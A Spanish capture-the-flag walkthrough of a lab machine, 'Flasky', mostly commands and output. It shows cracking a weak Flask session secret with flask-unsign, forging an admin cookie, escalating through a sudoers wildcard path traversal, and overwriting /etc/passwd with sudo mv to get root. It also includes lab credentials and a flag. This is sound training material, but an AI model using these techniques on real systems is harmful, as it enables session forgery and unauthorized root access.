# Flasky

**Dificultad: Medio**

***

### Reconocimiento

Empezamos comprobando conectividad y lanzando un escaneo completo de puertos:

```bash
ping -c 1 172.17.0.2
sudo nmap -p- -sS --open --min-rate 1000 -n -Pn 172.17.0.2 -oG allPorts
```

Resultado:

```
PORT     STATE SERVICE
22/tcp   open  ssh
5000/tcp open  upnp
```

Enumeramos versiones y servicios sobre los puertos abiertos:

```bash
sudo nmap -p22,5000 -sVC 172.17.0.2 -oN targeted
```

```
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u1 (protocol 2.0)
5000/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.11.15)
|_http-title: Did not follow redirect to /login
```

El servicio `Werkzeug` con redirección a `/login` nos indica que estamos ante una **aplicación Flask**. `whatweb` lo confirma:

```bash
whatweb -v http://172.17.0.2:5000
```

```
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.1 Python/3.11.15
Location: /login
```

En `/login`:

```
Title: CTF Terminal
PasswordField[password]
```

Pasamos a enumerar rutas con `ffuf`:

```bash
ffuf -c -u "http://172.17.0.2:5000/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt
```

Rutas encontradas (ignorando el ruido de la wordlist):

| Ruta         | Status | Notas               |
| ------------ | ------ | ------------------- |
| `/login`     | 200    | formulario login    |
| `/register`  | 200    | formulario registro |
| `/logout`    | 302    | requiere sesión     |
| `/dashboard` | 302    | requiere sesión     |

El flujo lógico es: registro → login → cookie de sesión → `/dashboard`.

***

### Explotación

#### Registro y análisis de la cookie

Nos registramos como `ander`, que queda con `user_id: 3`. Al hacer login obtenemos una cookie de sesión con el formato típico de Flask/itsdangerous:

```
.eJyrViooyk_LzElVslIqLU4tUtIBU_GZKUpWxhB2XmIuSDYxLwUoXQsAoNAQiw.avzkAw.I3FKgRydWzt6GqtZ3sBmIJ-UBVg
```

La cookie está estructurada en tres segmentos separados por puntos: `.<payload>.<timestamp>.<firma>`. El punto inicial indica que el payload va comprimido con zlib y codificado en Base64URL.

> **Concepto clave**: la cookie de sesión de Flask por defecto está **firmada, no cifrada**. Cualquiera puede leer el payload; quien tenga la `secret_key` puede forjarla.

Decodificamos el payload sin necesidad de la clave:

```python
import base64, zlib, json

cookie = ".eJyrViooyk_LzElVslIqLU4tUtIBU_GZKUpWxhB2XmIuSDYxLwUoXQsAoNAQiw.avzkAw.I3FKgRydWzt6GqtZ3sBmIJ-UBVg"
payload = cookie.split(".")[1]
raw = base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4))

try:
    data = json.loads(zlib.decompress(raw))
except zlib.error:
    data = json.loads(raw)

print(data)
```

```python
{'profile': 'user', 'user_id': 3, 'username': 'ander'}
```

El rol (`profile`) viaja en la cookie. Si controlamos la firma, controlamos el rol.

> Nota: `hashcat -m 16500` no sirve aquí. Ese modo es JWT HS256, y además itsdangerous usa un doble HMAC con derivación de clave (`salt = cookie-session`) que hashcat no implementa. La herramienta correcta es **`flask-unsign`**.

#### Crackeo de la `secret_key`

```bash
pip install flask-unsign
flask-unsign --unsign --cookie '<COOKIE>' \
  --wordlist /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt \
  --no-literal-eval
```

```
[*] Session decodes to: {'profile': 'user', 'user_id': 3, 'username': 'ander'}
[*] Starting brute-forcer with 8 threads..
[+] Found secret key after 17024 attempts
b'secret123'
```

La clave es **`b'secret123'`**: cae en apenas 17 000 intentos de rockyou.

#### Forja de cookie → `admin`

Con la clave en nuestro poder, firmamos una cookie nueva con `profile: admin`:

```bash
flask-unsign --sign \
  --cookie "{'profile': 'admin', 'user_id': 3, 'username': 'ander'}" \
  --secret 'secret123'
```

```
eyJwcm9maWxlIjoiYWRtaW4iLCJ1c2VyX2lkIjozLCJ1c2VybmFtZSI6ImFuZGVyIn0.avznig.QJn5KVFW5cIXkyJnEsi3TwuxHWE
```

Sustituimos la cookie `session` en el navegador (DevTools → Application → Cookies) y recargamos `/dashboard`:

```
ACCESS GRANTED
¡Enhorabuena! Has conseguido escalar privilegios modificando la cookie Flask.
SSH CREDENTIALS UNLOCKED:
peter:e6okFUI4
```

Obtenemos credenciales SSH válidas: **`peter:e6okFUI4`**.

#### Acceso SSH y primera flag

```bash
ssh-keygen -R 172.17.0.2   # la host key había cambiado entre arranques del contenedor
ssh peter@172.17.0.2
```

```bash
whoami      # peter
id          # uid=1000(peter) gid=1000(peter) groups=1000(peter),100(users)
ls          # user.txt
cat user.txt
```

```
DL_USER{Zk8N8v3+Sd50Q7m@P2x-Rb9@}
```

***

### Escalada de privilegios

#### Enumeración local

```bash
sudo -l
```

```
Matching Defaults entries for peter on e68979b3d56e:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin,
    use_pty

User peter may run the following commands on e68979b3d56e:
    (pan) NOPASSWD: /usr/bin/bash /home/pan/*
```

Análisis de la regla:

* Se ejecuta **como `pan`**, sin contraseña.
* `bash` con **un argumento** que empiece por `/home/pan/` y cualquier cosa después.

En sudoers, `*` **no es un glob de shell**: coincide con cualquier cadena, incluido `/`, y sudo **no normaliza** el argumento. Por tanto `/home/pan/../../tmp/pwn.sh` también casa con el patrón.

#### peter → pan (path traversal en sudoers)

```bash
echo 'bash -i' > /tmp/pwn.sh
sudo -u pan /usr/bin/bash /home/pan/../../tmp/pwn.sh
```

sudo ejecuta `bash /home/pan/../../tmp/pwn.sh` como `pan`, bash resuelve la ruta a `/tmp/pwn.sh` y lanza una shell interactiva:

```
pan@e68979b3d56e:/home/peter$ whoami
pan
pan@e68979b3d56e:/home/peter$ id
uid=1001(pan) gid=1001(pan) groups=1001(pan),100(users)
```

> Como `pan`, `sudo -l` devuelve **`BROKEN SUDO`**. No es que sudo esté roto: hay un **alias** en el `.bashrc`/`.profile` de pan (`alias sudo='echo BROKEN SUDO'`). Se salta con la ruta absoluta `/usr/bin/sudo` o con `\sudo`.

#### pan → root (sudo mv)

```bash
/usr/bin/sudo -l
```

```
Matching Defaults entries for pan on 8c3b90ec0fd2:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin,
    use_pty

User pan may run the following commands on 8c3b90ec0fd2:
    (ALL : ALL) NOPASSWD: /usr/bin/mv
```

`mv` vía sudo **no baja privilegios** y puede sobrescribir cualquier archivo del sistema sin respetar permisos ni propietario. En la práctica es equivalente a `NOPASSWD: ALL` (GTFOBins: `mv`).

`/etc/passwd` es legible por todos y sudo `mv` permite reemplazarlo. El truco: en `/etc/passwd`, el segundo campo normalmente es `x` y el hash real está en `/etc/shadow`; **si ponemos el hash directamente en el campo 2, el sistema lo usa y se salta `/etc/shadow` para ese usuario**. Así fijamos una contraseña conocida para `root` sin tocar `shadow`.

```bash
# 1. Hash de una contraseña conocida (SHA-512 crypt)
openssl passwd -6 'pwned123'
# $6$o50IfYmegGPTxMp7$v6AjF6z8SS/s..ElguveGyrhNox8auEk3tvwrgsR.e7zYsfh1DwY.duLGkaBBedGJRDhOBWbokQXHijYXYLwa0

# 2. Copia de /etc/passwd y sustitución SOLO de la línea de root
cp /etc/passwd /tmp/passwd.new
sed -i 's|^root:x:|root:$6$o50IfYmegGPTxMp7$v6AjF6z8SS/s..ElguveGyrhNox8auEk3tvwrgsR.e7zYsfh1DwY.duLGkaBBedGJRDhOBWbokQXHijYXYLwa0:|' /tmp/passwd.new

# 3. Verificación ANTES del mv (crítico)
grep '^root:' /tmp/passwd.new
wc -l /tmp/passwd.new /etc/passwd   # deben coincidir

# 4. Sobrescribir con sudo mv (ruta absoluta para saltar el alias)
/usr/bin/sudo /usr/bin/mv /tmp/passwd.new /etc/passwd

# 5. Entrar como root
su root
# Password: pwned123
```

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
```

Ya está!
